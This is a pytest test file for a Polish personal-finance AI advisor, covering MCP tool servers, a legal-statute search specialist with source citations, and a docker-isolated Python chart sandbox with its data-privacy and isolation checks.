def test_disabled_server_is_not_started_or_offered(mcp_app, llm) -> None:
    client = mcp_app([entry("off", ["news"], enabled=False)])
    llm.turns = via("ask_explorer", [], text_turn("ok"))
    send(client, "Cześć")
    assert not any(n.startswith("off__") for n in offered(llm, 1))


def test_without_config_the_advisor_behaves_as_before(
    auth_client, llm, monkeypatch, tmp_path
) -> None:
    monkeypatch.setenv("COFFER_MCP_CONFIG", str(tmp_path / "missing.json"))
    get_settings.cache_clear()
    try:
        llm.turns = [text_turn("ok")]
        assert send(auth_client, "Cześć")[0] == 200
        assert auth_client.get("/api/advisor/status").json()["mcp_servers"] == []
    finally:
        get_settings.cache_clear()


def test_stats_per_mcp_server(mcp_app, llm) -> None:
    client = mcp_app(
        [entry("fakenews", ["news"], network=True), entry("fakeweb", ["search"], network=True)]
    )
    llm.turns = via(
        "ask_explorer",
        [
            tool_turn("fakenews__news", {"symbol": "PKN.WA"}, call_id="c1"),
            tool_turn("fakenews__news", {"symbol": "CDR.WA"}, call_id="c2"),
            tool_turn("fakenews__news", {"symbol": "PKO.WA"}, call_id="c3"),
            # blocked through an e-mail (an amount would not be tainted here)
            tool_turn("fakeweb__search", {"query": "user@example.com"}, call_id="c4"),
        ],
        text_turn("Gotowe."),
    )
    cid = chat_id_of(send(client, "Wiadomości")[1])
    adv = client.get(f"/api/advisor/chats/{cid}/advanced").json()
    servers = {s["name"]: s for s in adv["usage"]["servers"]}
    assert servers["fakenews"]["calls"] == 3 and servers["fakenews"]["blocked"] == 0
    assert servers["fakeweb"]["blocked"] == 1 and servers["fakeweb"]["failed"] == 0


@pytest.mark.parametrize(
    "status,ok", [("blocked", True), ("ok", True), ("error", True), ("denied", False)]
)
def test_tool_call_status_check_accepts_blocked_only_as_new_value(
    db: Session, user: User, status, ok
) -> None:
    chat = make_chat(db, user)
    msg = _message(chat, role="assistant")
    db.add(msg)
    db.commit()
    call = LlmCall(
        user_id=user.id, chat_id=chat.id, message_id=msg.id, seq=1, model="m",
        prompt_version="1", request={}, response={},
    )  # fmt: skip
    db.add(call)
    db.commit()
    db.add(
        ToolCall(
            user_id=user.id, chat_id=chat.id, message_id=msg.id, llm_call_id=call.id,
            call_id="c", name="x__y", source="mcp:x", args={}, result={}, status=status,
            duration_ms=1,
        )
    )  # fmt: skip
    if ok:
        db.commit()
    else:
        with pytest.raises(IntegrityError):
            db.commit()
        db.rollback()


# --- Real MCP servers + real Ollama (skipped unless both are available) ---

SMOKE_MODEL = "qwen3:8b"


def _smoke_ready() -> bool:
    try:
        tags = httpx.get("http://localhost:11434/api/tags", timeout=1).json()
        httpx.get("https://query1.finance.yahoo.com/", timeout=3)
    except (httpx.HTTPError, ValueError):
        return False
    return any(m["name"] == SMOKE_MODEL for m in tags.get("models", []))


@pytest.fixture
def real_mcp_app(user, monkeypatch):
    """The app with the repo's mcp_servers.json (real market and fetch servers) and real Ollama."""
    monkeypatch.delenv("COFFER_MCP_CONFIG", raising=False)
    get_settings.cache_clear()
    app.dependency_overrides.pop(get_llm, None)
    fresh = create_app()
    fresh.dependency_overrides = app.dependency_overrides
    with _TestClient(fresh) as client:
        login_as(client, user)
        _wait_for_hub(client, ["stockatoo-market"], timeout=60)
        yield client
    get_settings.cache_clear()


def _tools_used(client: TestClient, events) -> list[str]:
    adv = client.get(f"/api/advisor/chats/{chat_id_of(events)}/advanced").json()
    return [t["name"] for t in adv["tool_calls"]]


@pytest.mark.ollama
@pytest.mark.internet
@pytest.mark.skipif(not _smoke_ready(), reason="needs Ollama with qwen3:8b and the internet")
def test_real_orlen_price_uses_symbol_search_and_quote(real_mcp_app) -> None:
    _, events, _ = send(real_mcp_app, "Ile kosztuje teraz akcja Orlenu?", model=SMOKE_MODEL)
    used = _tools_used(real_mcp_app, events)
    # The spec says Stocky *can* search first; a model that already knows PKN.WA may skip it.
    assert "stockatoo-market__get_quote" in used
    assert one(events, "done")["status"] == "complete"


@pytest.mark.ollama
@pytest.mark.internet
@pytest.mark.skipif(not _smoke_ready(), reason="needs Ollama with qwen3:8b and the internet")
def test_real_news_question_calls_news_and_lists_sources(real_mcp_app) -> None:
    _, events, _ = send(real_mcp_app, "Co słychać w wiadomościach o PKN.WA?", model=SMOKE_MODEL)
    assert "stockatoo-market__ticker_news" in _tools_used(real_mcp_app, events)
    assert one(events, "done")["sources"]


# --- add-legal-knowledge: legal specialist ---

LEGAL = "legal"
LEGAL_ONLY_TOOLS = {"search_law"}
KNOWLEDGE_MANIFEST = Path(__file__).parent.parent / "knowledge" / "fixtures" / "manifest.toml"


def _wipe_knowledge(engine) -> None:
    with engine.begin() as conn:
        conn.execute(
            sql_text("TRUNCATE knowledge_passages, knowledge_documents RESTART IDENTITY CASCADE")
        )


@pytest.fixture
def knowledge_on(db: Session, test_engine, monkeypatch):
    """Embedding model 'installed' and the fixture corpus built with the fake embedder."""
    from coffer.knowledge import ingest
    from coffer.knowledge import service as knowledge
    from tests.knowledge.test_knowledge import FakeEmbedder

    _wipe_knowledge(test_engine)
    fake = FakeEmbedder()
    monkeypatch.setattr(knowledge, "get_embedder", lambda: fake)
    monkeypatch.setattr(knowledge, "model_installed", lambda: True)
    ingest.refresh(db, fake, KNOWLEDGE_MANIFEST)
    db.commit()
    yield fake
    db.rollback()  # end the test session's open transaction, or TRUNCATE waits on its lock
    _wipe_knowledge(test_engine)


@pytest.fixture
def knowledge_empty(test_engine, monkeypatch):
    """Model installed but the corpus not built."""
    from coffer.knowledge import service as knowledge
    from tests.knowledge.test_knowledge import FakeEmbedder

    _wipe_knowledge(test_engine)
    fake = FakeEmbedder()
    monkeypatch.setattr(knowledge, "get_embedder", lambda: fake)
    monkeypatch.setattr(knowledge, "model_installed", lambda: True)
    yield fake


@pytest.fixture
def knowledge_no_model(test_engine, monkeypatch):
    from coffer.knowledge import service as knowledge

    _wipe_knowledge(test_engine)
    monkeypatch.setattr(knowledge, "model_installed", lambda: False)


BELKA = {"query": "podatek Belki od zysków kapitałowych", "as_of": "2026-01-01"}
IKZE = {"query": "wpłaty na IKZE roczny limit wpłat", "as_of": "2026-01-01"}


def _legal_specs(client) -> dict:
    return {s["name"]: s for s in client.get("/api/advisor/status").json()["specialists"]}


def test_legal_advisor_is_offered_when_the_knowledge_base_is_ready(
    auth_client, llm, knowledge_on
) -> None:
    llm.turns = [text_turn("ok")]
    send(auth_client, "Cześć")
    assert "ask_legal" in tool_names(llm.requests[0])


def test_tax_question_is_delegated_and_cites_the_passages(auth_client, llm, knowledge_on) -> None:
    llm.turns = delegate(
        "ask_legal",
        "Czy podatek Belki dotyczy zysku z ETF-u na IKE?",
        [
            tool_turn("search_law", BELKA, call_id="l1"),
            tool_turn("search_law", IKZE, call_id="l2"),
            text_turn("Podatek Belki obowiązuje [1]."),
        ],
    ) + [text_turn("Tak, zapłacisz podatek (art. 30a).")]
    code, events, _ = send(auth_client, "Czy zapłacę podatek Belki od zysku z ETF-u na IKE?")
    assert code == 200
    (d,) = delegations(events)
    assert (
        d["name"] == "ask_legal" and d["source"] == "specialist" and "Doradca prawny" in d["label"]
    )
    inner = nested(events, d["call_id"])
    assert [c["name"] for c in inner] == ["search_law", "search_law"]
    assert all(c["specialist"] == LEGAL and c["source"] == "knowledge" for c in inner)
    assert all(c["label"] == "Szukanie w ustawach" for c in inner)
    res = result_of(events, "l1")
    assert res["status"] == "ok" and res["result"]["as_of"] == "2026-01-01"
    assert any(p["act_key"] == "pit" for p in res["result"]["passages"])
    done = one(events, "done")
    assert done["status"] == "complete"
    units = {(s["act"], s["unit"]) for s in done["legal_sources"]}
    assert any("podatku dochodowym" in act and u.startswith("art. 30a") for act, u in units)


def test_search_law_passages_carry_numbers_and_metadata(auth_client, llm, knowledge_on) -> None:
    llm.turns = via("ask_legal", [tool_turn("search_law", BELKA, call_id="l1")], text_turn("ok"))
    events = send(auth_client, "Podatek Belki?")[1]
    passages = result_of(events, "l1")["result"]["passages"]
    assert passages and [p["n"] for p in passages] == list(range(1, len(passages) + 1))
    assert len(passages) <= 8
    for p in passages:
        assert {"act", "act_key", "dz_u_ref", "unit", "text", "version_date", "in_force_from",
                "in_force_to", "source_url"} <= set(p)  # fmt: skip
        assert p["source_url"].startswith("https://isap.sejm.gov.pl/")


def test_search_law_respects_the_requested_date(auth_client, llm, knowledge_on) -> None:
    q = "osobiste konto inwestycyjne limit wpłat"
    llm.turns = via(
        "ask_legal",
        [
            tool_turn("search_law", {"query": q, "as_of": "2026-12-19"}, call_id="l1"),
            tool_turn("search_law", {"query": q, "as_of": "2027-03-01"}, call_id="l2"),
        ],
        text_turn("ok"),
    )
    events = send(auth_client, "OKI?")[1]
    before = result_of(events, "l1")["result"]["passages"]
    after = result_of(events, "l2")["result"]["passages"]
    assert all(p["act_key"] != "oki" for p in before)
    assert any(p["act_key"] == "oki" and p["in_force_from"] == "2027-01-01" for p in after)


def test_nothing_in_the_knowledge_base_cites_no_act(auth_client, llm, knowledge_on, db) -> None:
    # nothing is in force in 1990, so the search finds no passage at all
    llm.turns = via(
        "ask_legal",
        [
            tool_turn(
                "search_law",
                {"query": "podatek od kryptowalut", "as_of": "1990-01-01"},
                call_id="l1",
            )
        ],
        text_turn("Baza wiedzy nie zawiera źródła na to pytanie."),
    )
    events = send(auth_client, "Jak opodatkowane są kryptowaluty?")[1]
    assert result_of(events, "l1")["result"]["passages"] == []
    done = one(events, "done")
    assert not done.get("legal_sources")
    cid = chat_id_of(events)
    msg = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]
    assert msg["legal_sources"] == []


def test_legal_rules_and_user_numbers_go_to_two_specialists(
    auth_client, llm, knowledge_on, db, user, category_id
) -> None:
    _seed_last_month(db, user, category_id)
    llm.turns = [
        tool_turn("ask_legal", {"task": "Limit wpłat na IKZE i ulga podatkowa"}, call_id="d1"),
        tool_turn("search_law", IKZE, call_id="l1"),
        text_turn("Raport prawny."),
        tool_turn("ask_analyst", {"task": "Ile mogę odłożyć miesięcznie?"}, call_id="d2"),
        text_turn("Raport analityka."),
        text_turn("Wpłacając na IKZE zaoszczędzisz podatek."),
    ]
    cid = chat_id_of(send(auth_client, "Ile zaoszczędzę na podatku, wpłacając na IKZE?")[1])
    legal_req = llm.requests[1]
    assert [m["role"] for m in legal_req.messages] == ["system", "user"]
    blob = json.dumps(legal_req.messages, ensure_ascii=False)
    assert "4321" not in blob and "Jedzenie" not in blob and "Dzisiejsza data" not in blob
    names = tool_names(legal_req)
    assert names == LEGAL_ONLY_TOOLS
    assert not any("__" in n for n in names)
    raw = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()["llm_calls"][1]
    assert raw["specialist"] == LEGAL
    assert "4321" not in json.dumps(raw["request"], ensure_ascii=False)
    assert {t["function"]["name"] for t in raw["request"]["tools"]} == LEGAL_ONLY_TOOLS
    analyst_req = next(r for r in llm.requests if "spending_by_category" in tool_names(r))
    assert "search_law" not in tool_names(analyst_req)


def test_legal_question_is_delegated_to_the_legal_advisor(auth_client, llm, knowledge_on) -> None:
    llm.turns = via(
        "ask_legal",
        [tool_turn("search_law", IKZE, call_id="l1")],
        text_turn("Limit wynika z ustawy."),
        task="Limit wpłat na IKZE w tym roku",
    )
    events = send(auth_client, "Ile mogę wpłacić na IKZE w tym roku?")[1]
    (d,) = delegations(events)
    assert d["name"] == "ask_legal"
    (inner,) = nested(events, d["call_id"])
    assert inner["name"] == "search_law" and inner["specialist"] == LEGAL
    assert result_of(events, d["call_id"])["status"] == "ok"
    assert one(events, "done")["status"] == "complete"


def test_cited_passages_are_listed_from_the_tool_results_and_saved(
    auth_client, llm, knowledge_on
) -> None:
    llm.turns = delegate(
        "ask_legal",
        "Limit wpłat na IKZE",
        [tool_turn("search_law", IKZE, call_id="l1"), text_turn("Limit opisuje [1] i [2].")],
    ) + [text_turn("Limit opisuje art. 999 Ustawy Fikcyjnej.")]  # invented citation in the answer
    events = send(auth_client, "Limit na IKZE?")[1]
    done = one(events, "done")
    returned = result_of(events, "l1")["result"]["passages"]
    sources = done["legal_sources"]
    assert len(sources) == min(2, len(returned))
    for s in sources:
        assert set(s) >= {"act", "dz_u_ref", "unit", "version_date", "source_url"}
        assert s["source_url"].startswith("https://isap.sejm.gov.pl/")
    returned_units = {(p["act"], p["unit"]) for p in returned}
    assert {(s["act"], s["unit"]) for s in sources} <= returned_units
    assert not any("999" in s["unit"] or "Fikcyjnej" in s["act"] for s in sources)
    cid = chat_id_of(events)
    msg = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]
    assert msg["legal_sources"] == sources


def test_no_legal_sources_when_the_knowledge_base_was_not_used(
    auth_client, llm, knowledge_on
) -> None:
    llm.turns = via("ask_analyst", [tool_turn("calculate", {"expression": "2+2"})], text_turn("4"))
    events = send(auth_client, "2+2")[1]
    assert not one(events, "done").get("legal_sources")
    cid = chat_id_of(events)
    msg = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]
    assert msg["legal_sources"] == []


def test_legal_sources_of_another_users_chat_are_not_visible(
    auth_client, other_auth_client, llm, knowledge_on
) -> None:
    llm.turns = via("ask_legal", [tool_turn("search_law", IKZE)], text_turn("ok"))
    cid = chat_id_of(send(auth_client, "Limit na IKZE?")[1])
    assert other_auth_client.get(f"/api/advisor/chats/{cid}").status_code == 404


def test_embedding_model_missing_hides_the_legal_advisor(
    auth_client, llm, knowledge_no_model
) -> None:
    llm.turns = [text_turn("Baza wiedzy prawnej jest niedostępna.")]
    code, events, _ = send(auth_client, "Ile mogę wpłacić na IKZE w tym roku?")
    assert code == 200 and one(events, "done")["status"] == "complete"
    assert "ask_legal" not in tool_names(llm.requests[0])
    assert {"ask_analyst", "ask_explorer"} <= tool_names(llm.requests[0])
    legal = _legal_specs(auth_client)[LEGAL]
    assert legal["label"] == "Doradca prawny"
    assert legal["status"] != "available"
    assert legal["reason"] == "Zainstaluj model `bge-m3`"


def test_empty_knowledge_base_hides_the_legal_advisor(auth_client, llm, knowledge_empty) -> None:
    llm.turns = [text_turn("ok")]
    send(auth_client, "Cześć")
    assert "ask_legal" not in tool_names(llm.requests[0])
    legal = _legal_specs(auth_client)[LEGAL]
    assert legal["status"] != "available"
    assert legal["reason"] == "Uruchom `make knowledge`"


def test_unavailable_legal_advisor_does_not_break_other_delegations(
    auth_client, llm, knowledge_no_model
) -> None:
    llm.turns = via("ask_analyst", [tool_turn("calculate", {"expression": "2+2"})], text_turn("4"))
    code, events, _ = send(auth_client, "2+2")
    assert code == 200 and one(events, "done")["status"] == "complete"


def test_panel_lists_the_legal_advisor_with_its_tool_and_status(
    auth_client, llm, knowledge_on
) -> None:
    specs = _legal_specs(auth_client)
    legal = specs[LEGAL]
    assert legal["label"] == "Doradca prawny"
    assert legal["status"] == "available" and legal["reason"] is None
    assert [(t["name"], t["label"]) for t in legal["tools"]] == [
        ("search_law", "Szukanie w ustawach")
    ]
    assert {"analyst", "explorer"} <= set(specs)
    assert all(s["status"] in ("available", "unavailable") for s in specs.values())


def test_unavailable_legal_advisor_still_lists_its_tool_in_the_panel(
    auth_client, llm, knowledge_no_model
) -> None:
    legal = _legal_specs(auth_client)[LEGAL]
    assert [t["label"] for t in legal["tools"]] == ["Szukanie w ustawach"]


def test_report_citing_no_passage_lists_no_legal_sources(auth_client, llm, knowledge_on) -> None:
    # the search finds passages on a normal date, but the legal report cites none of them
    llm.turns = delegate(
        "ask_legal",
        "Opodatkowanie kryptowalut",
        [
            tool_turn("search_law", {"query": "kryptowaluty", "as_of": "2026-01-01"}, call_id="l1"),
            text_turn("Baza wiedzy nie ma źródła dla tego pytania."),
        ],
    ) + [text_turn("Baza wiedzy nie zawiera źródła na to pytanie.")]
    events = send(auth_client, "Jak opodatkowane są kryptowaluty?")[1]
    assert result_of(events, "l1")["result"]["passages"]  # something was returned
    assert not one(events, "done").get("legal_sources")
    cid = chat_id_of(events)
    msg = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]
    assert msg["legal_sources"] == []


def test_two_searches_number_passages_continuously_and_citation_picks_one(
    auth_client, llm, knowledge_on, db
) -> None:
    from coffer.knowledge import service as knowledge

    first_count = len(knowledge.search(db, knowledge_on, BELKA["query"], dt.date(2026, 1, 1)))
    second_first = first_count + 1
    llm.turns = delegate(
        "ask_legal",
        "Podatek i limit IKZE",
        [
            tool_turn("search_law", BELKA, call_id="l1"),
            tool_turn("search_law", IKZE, call_id="l2"),
            text_turn(f"Limit wynika z [{second_first}]."),
        ],
    ) + [text_turn("Limit wynika z ustawy.")]
    events = send(auth_client, "Podatek i limit na IKZE?")[1]
    p1 = result_of(events, "l1")["result"]["passages"]
    p2 = result_of(events, "l2")["result"]["passages"]
    numbers = [p["n"] for p in p1 + p2]
    assert numbers == list(range(1, len(numbers) + 1))
    assert p2[0]["n"] == second_first
    sources = one(events, "done")["legal_sources"]
    assert len(sources) == 1
    assert (sources[0]["act"], sources[0]["unit"]) == (p2[0]["act"], p2[0]["unit"])
    assert sources[0]["source_url"] == p2[0]["source_url"]


# --- add-analyst-sandbox: run_python (docker faked at subprocess.run in advisor.sandbox) ---

CAPTION_CODE = "from stocky import chart\nchart.line([1, 2], [3, 4])\nchart.save()"
PNG = b"\x89PNG\r\n\x1a\nfake-chart-bytes"


class FakePopen:
    """The `docker run` process: stdin collects the payload, stdout serves the runner's JSON."""

    def __init__(self, fake: "FakeDocker", argv: list[str]) -> None:
        import io
        import threading

        self.fake, self.argv = fake, argv
        self.returncode: int | None = None
        self.killed = threading.Event()
        self.stdin = self
        self.written = b""
        self.stdout = self
        self._buf = io.BytesIO()
        self.mode = "ok"

    # stdin
    def write(self, data: bytes) -> int:
        self.written += data
        return len(data)

    def close(self) -> None:
        self.fake.payloads.append(json.loads(self.written))
        self._buf = __import__("io").BytesIO(self.fake.next_stdout(self))

    # stdout
    def read(self, n: int = -1) -> bytes:
        if self.mode == "timeout":
            self.killed.wait(30)  # blocks like a program that never ends, until kill()
            return b""
        for _ in range(500):  # the payload is written by another thread
            if self.written and self._buf.getvalue() is not None and self.fake.fed(self):
                break
            time.sleep(0.01)
        return self._buf.read(n)

    def wait(self, timeout=None) -> int:
        self.returncode = 137 if self.mode in ("oom", "timeout", "big") else 0
        return self.returncode

    def kill(self) -> None:
        self.killed.set()
        self.fake.popen_killed.append(self.argv)


class FakeDocker:
    """Stands in for the docker CLI: `subprocess.run` for inspect/kill, `Popen` for `run`."""

    def __init__(self) -> None:
        self.state = "up"  # "up" | "no_docker" | "no_image"
        self.outputs: list = []  # per `docker run`: dict, "timeout", "oom" or "big"
        self.argvs: list[list[str]] = []
        self.payloads: list[dict] = []
        self.kills: list[list[str]] = []
        self.popen_killed: list[list[str]] = []
        self._fed: set[int] = set()
        self._modes: dict[int, str] = {}

    def fed(self, proc: FakePopen) -> bool:
        return id(proc) in self._fed

    def next_stdout(self, proc: FakePopen) -> bytes:
        import base64

        out = self.outputs.pop(0) if self.outputs else {"png_b64": None, "text": "", "error": None}
        proc.mode = out if isinstance(out, str) else "ok"
        self._fed.add(id(proc))
        if out == "big":
            return b"x" * 1_600_000
        if isinstance(out, str):
            return b""
        out = dict(out)
        if out.get("png") is not None:
            out["png_b64"] = base64.b64encode(out.pop("png")).decode()
        out.pop("png", None)
        return json.dumps({"png_b64": None, "text": "", "error": None, **out}).encode()

    def popen(self, argv, **kw) -> FakePopen:
        assert argv[:2] == ["docker", "run"], argv
        if self.state == "no_docker":
            raise FileNotFoundError("docker")
        assert kw.get("stdin") is not None and kw.get("stdout") is not None
        self.argvs.append(list(argv))
        return FakePopen(self, list(argv))

    def __call__(self, argv, *args, **kw):
        import subprocess

        if not argv or argv[0] != "docker":
            raise AssertionError(f"unexpected subprocess: {argv}")
        done = subprocess.CompletedProcess
        if argv[1:3] == ["image", "inspect"]:
            self.argvs.append(list(argv))
            if self.state == "no_docker":
                raise FileNotFoundError("docker")
            return done(argv, 0 if self.state == "up" else 1, b"[]", b"")
        assert argv[1] == "kill", argv
        self.argvs.append(list(argv))
        self.kills.append(list(argv))
        return done(argv, 0, b"", b"")

    def runs(self) -> list[list[str]]:
        return [a for a in self.argvs if a[1] == "run"]


def _reset_sandbox_cache() -> None:
    from coffer.advisor import sandbox

    for name in dir(sandbox):
        if "cache" not in name.lower() or name.startswith("__"):
            continue
        obj = getattr(sandbox, name)
        if hasattr(obj, "cache_clear"):
            obj.cache_clear()
        elif isinstance(obj, (dict, list, set)):
            obj.clear()
        elif obj is not None and not callable(obj) and not isinstance(obj, (str, int, float)):
            setattr(sandbox, name, None)
        elif isinstance(obj, (int, float)) and not isinstance(obj, bool):
            setattr(sandbox, name, None)


@pytest.fixture
def docker(monkeypatch):
    from coffer.advisor import sandbox

    fake = FakeDocker()
    _reset_sandbox_cache()
    monkeypatch.setattr(sandbox.subprocess, "run", fake)
    monkeypatch.setattr(sandbox.subprocess, "Popen", fake.popen)
    monkeypatch.setattr(sandbox, "OUTER_TIMEOUT_S", 0.3)  # keeps the timeout test fast
    yield fake
    _reset_sandbox_cache()


def _chart_turns(*codes: str, final="Gotowe.") -> list:
    return [
        *(tool_turn("run_python", {"code": c}, call_id=f"p{i}") for i, c in enumerate(codes, 1)),
        text_turn("Raport."),
    ]


def _analyst_specs(client) -> dict:
    return {t["name"]: t for t in _legal_specs(client)["analyst"]["tools"]}


def _chart_rows(db: Session) -> list:
    db.expire_all()
    rows = db.execute(sql_text("SELECT id, user_id, tool_call_id FROM advisor_charts"))
    return list(rows.all())


def test_custom_chart_is_drawn_stored_and_shown(auth_client, llm, docker, db, user) -> None:
    docker.outputs = [{"png": PNG, "text": "tygodnie: 52"}]
    llm.turns = delegate(
        "ask_analyst", "Wykres wydatków na jedzenie", _chart_turns(CAPTION_CODE)
    ) + [text_turn("Oto wykres.")]
    code, events, _ = send(auth_client, "Pokaż moje wydatki na jedzenie tydzień po tygodniu w 2026")
    assert code == 200
    res = result_of(events, "p1")
    assert res["status"] == "ok" and isinstance(res["chart_id"], int)
    assert res["result"]["chart"] is True and res["result"]["text"] == "tygodnie: 52"
    assert "png" not in json.dumps(res["result"]).lower()
    assert PNG.decode("latin-1") not in json.dumps(res)
    img = auth_client.get(f"/api/advisor/charts/{res['chart_id']}")
    assert img.status_code == 200 and img.headers["content-type"] == "image/png"
    assert img.content == PNG
    assert "no-store" in img.headers["cache-control"]
    assert img.headers["x-content-type-options"] == "nosniff"
    # saved chat carries the same chart on the nested tool call, the code is its argument
    cid = chat_id_of(events)
    msg = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]
    inner = [c for c in msg["tool_calls"] if c["name"] == "run_python"]
    assert [c["chart_id"] for c in inner] == [res["chart_id"]]
    assert inner[0]["args"] == {"code": CAPTION_CODE} and inner[0]["label"] == "Wykres z kodu"
    assert [r.user_id for r in _chart_rows(db)] == [user.id]
    # the model never gets the bytes
    assert "fake-chart-bytes" not in json.dumps([m for r in llm.requests for m in r.messages])
    assert "png_b64" not in json.dumps([m for r in llm.requests for m in r.messages])


def test_sandbox_data_has_no_identity_and_only_the_current_user(
    auth_client, llm, docker, db, user, make_user, category_id
) -> None:
    other = make_user(email="inny@example.com")
    food = category_id("Jedzenie")
    add_tx(db, user, dt.date(2026, 10, 7), "-12.34", food)
    add_tx(db, other, dt.date(2026, 10, 7), "-99.99", food)
    docker.outputs = [{"png": PNG}]
    llm.turns = via("ask_analyst", _chart_turns("print(1)")[:-1], text_turn("ok"))
    send(auth_client, "Wykres")
    (payload,) = docker.payloads
    assert payload["code"] == "print(1)"
    blob = json.dumps(payload["data"], ensure_ascii=False)
    assert "-12.34" in blob and "99.99" not in blob
    assert user.email not in blob and "haslo12345" not in blob and "inny@example.com" not in blob
    assert "user_id" not in blob and "email" not in blob


def test_sandbox_runs_with_the_isolation_flags_and_no_shell(auth_client, llm, docker) -> None:
    docker.outputs = [{"png": PNG}]
    llm.turns = via("ask_analyst", _chart_turns("print(1)")[:-1], text_turn("ok"))
    send(auth_client, "Wykres")
    (argv,) = docker.runs()
    joined = " ".join(argv)
    assert argv[:2] == ["docker", "run"]
    for flag in ("--rm", "--read-only", "--cap-drop ALL", "--cpus 1", "--pids-limit 64",
                 "--memory 512m", "--memory-swap 512m", "--user 65534:65534",
                 "--security-opt no-new-privileges", "--network none"):  # fmt: skip
        assert flag in joined, flag
    assert argv[-1].startswith("stockatoo-sandbox:")


def test_failed_program_is_shown_failed_and_a_fixed_one_succeeds(
    auth_client, llm, docker, db
) -> None:
    docker.outputs = [
        {"error": "Traceback (most recent call last):\nNameError: name 'x' is not defined"},
        {"png": PNG, "text": "ok"},
    ]
    llm.turns = delegate("ask_analyst", "Wykres", _chart_turns("print(x)", CAPTION_CODE)) + [
        text_turn("Poprawiony wykres.")
    ]
    code, events, _ = send(auth_client, "Narysuj wykres")
    assert code == 200
    bad, good = result_of(events, "p1"), result_of(events, "p2")
    assert bad["status"] == "error" and "NameError" in json.dumps(bad["result"])
    assert not bad.get("chart_id")
    assert good["status"] == "ok" and good["chart_id"]
    # the analyst's second request carries the end of the error
    assert "NameError" in json.dumps([m for m in llm.requests[2].messages], ensure_ascii=False)
    assert len(_chart_rows(db)) == 1
    assert one(events, "done")["status"] == "complete"


def test_only_the_analyst_is_offered_run_python(auth_client, llm, docker, knowledge_on) -> None:
    llm.turns = (
        delegate("ask_analyst", "a", [text_turn("r")])
        + delegate("ask_explorer", "e", [text_turn("r")], call_id="d2")
        + delegate("ask_legal", "l", [text_turn("r")], call_id="d3")
        + [text_turn("Koniec.")]
    )
    send(auth_client, "Pytanie")
    offered_by_request = [tool_names(r) for r in llm.requests]
    holders = [i for i, names in enumerate(offered_by_request) if "run_python" in names]
    assert len(holders) == 1
    assert "get_month_summary" in offered_by_request[holders[0]]  # that one is the analyst's
    assert "run_python" not in offered_by_request[0]  # Stocky


def test_docker_not_running_hides_the_tool_and_says_so_in_the_panel(
    auth_client, llm, docker
) -> None:
    docker.state = "no_docker"
    tool = _analyst_specs(auth_client)["run_python"]
    assert tool["status"] == "unavailable" and tool["reason"] == "Uruchom Dockera"
    llm.turns = delegate("ask_analyst", "Wykres", [text_turn("Wykres jest niedostępny.")]) + [
        text_turn("Wykres jest teraz niedostępny.")
    ]
    code, events, _ = send(auth_client, "Narysuj wykres")
    assert code == 200 and one(events, "done")["status"] == "complete"
    assert all("run_python" not in tool_names(r) for r in llm.requests)
    assert not docker.runs()


def test_missing_image_hides_the_tool_with_the_build_hint(auth_client, llm, docker) -> None:
    docker.state = "no_image"
    tool = _analyst_specs(auth_client)["run_python"]
    assert tool["status"] == "unavailable"
    assert tool["reason"] == "Zbuduj obraz: `make sandbox-image`"
    llm.turns = delegate("ask_analyst", "Wykres", [text_turn("r")]) + [text_turn("ok")]
    send(auth_client, "Narysuj wykres")
    assert all("run_python" not in tool_names(r) for r in llm.requests)


def test_available_sandbox_is_listed_in_the_panel_without_a_reason(auth_client, docker) -> None:
    tool = _analyst_specs(auth_client)["run_python"]
    assert tool["label"] == "Wykres z kodu"
    assert tool.get("status", "available") == "available" and not tool.get("reason")
    others = {n: t for n, t in _analyst_specs(auth_client).items() if n != "run_python"}
    assert all(t.get("status") in (None, "available") for t in others.values())


def test_other_users_chart_is_404(auth_client, other_auth_client, llm, docker) -> None:
    docker.outputs = [{"png": PNG}]
    llm.turns = via("ask_analyst", _chart_turns("print(1)")[:-1], text_turn("ok"))
    chart_id = result_of(send(auth_client, "Wykres")[1], "p1")["chart_id"]
    assert other_auth_client.get(f"/api/advisor/charts/{chart_id}").status_code == 404
    assert auth_client.get(f"/api/advisor/charts/{chart_id}").status_code == 200


def test_chart_endpoint_unknown_id_is_404_and_needs_login(auth_client) -> None:
    assert auth_client.get("/api/advisor/charts/999999").status_code == 404
    assert TestClient(app).get("/api/advisor/charts/1").status_code == 401


def test_deleting_a_chat_deletes_its_charts(auth_client, llm, docker, db) -> None:
    docker.outputs = [{"png": PNG}, {"png": PNG}]
    llm.turns = via("ask_analyst", _chart_turns("print(1)", "print(2)")[:-1], text_turn("ok"))
    events = send(auth_client, "Dwa wykresy")[1]
    ids = [result_of(events, f"p{i}")["chart_id"] for i in (1, 2)]
    assert len(_chart_rows(db)) == 2
    assert auth_client.delete(f"/api/advisor/chats/{chat_id_of(events)}").status_code == 204
    assert _chart_rows(db) == []
    assert all(auth_client.get(f"/api/advisor/charts/{i}").status_code == 404 for i in ids)


def test_deleting_the_account_deletes_its_charts_and_keeps_others(
    auth_client, other_auth_client, llm, docker, db
) -> None:
    docker.outputs = [{"png": PNG}, {"png": PNG}]
    llm.turns = via("ask_analyst", _chart_turns("print(1)")[:-1], text_turn("ok")) + via(
        "ask_analyst", _chart_turns("print(2)")[:-1], text_turn("ok")
    )
    send(auth_client, "Wykres A")
    send(other_auth_client, "Wykres B")
    assert len(_chart_rows(db)) == 2
    r = auth_client.request("DELETE", "/api/auth/account", json={"password": "haslo12345"})
    assert r.status_code == 204
    assert len(_chart_rows(db)) == 1


def test_amount_in_the_text_comes_from_the_spending_tool_not_the_program(
    auth_client, llm, docker, db, user, category_id
) -> None:
    seed_spending(db, user, category_id)
    docker.outputs = [{"png": PNG, "text": "suma: 999999.99"}]
    args = {"from_month": "2026-10", "to_month": "2026-10"}
    llm.turns = delegate("ask_analyst", "Wykres i kwota", [
        tool_turn("spending_by_category", args, call_id="a1"),
        tool_turn("run_python", {"code": CAPTION_CODE}, call_id="p1"),
        text_turn("Jedzenie w październiku: 0.07 zł."),
    ]) + [text_turn("Wydano 0.07 zł na jedzenie.")]  # fmt: skip
    events = send(auth_client, "Wykres i ile wydałem na jedzenie")[1]
    spent = json.dumps(result_of(events, "a1")["result"])
    assert "0.07" in spent and result_of(events, "a1")["status"] == "ok"
    assert result_of(events, "p1")["status"] == "ok"
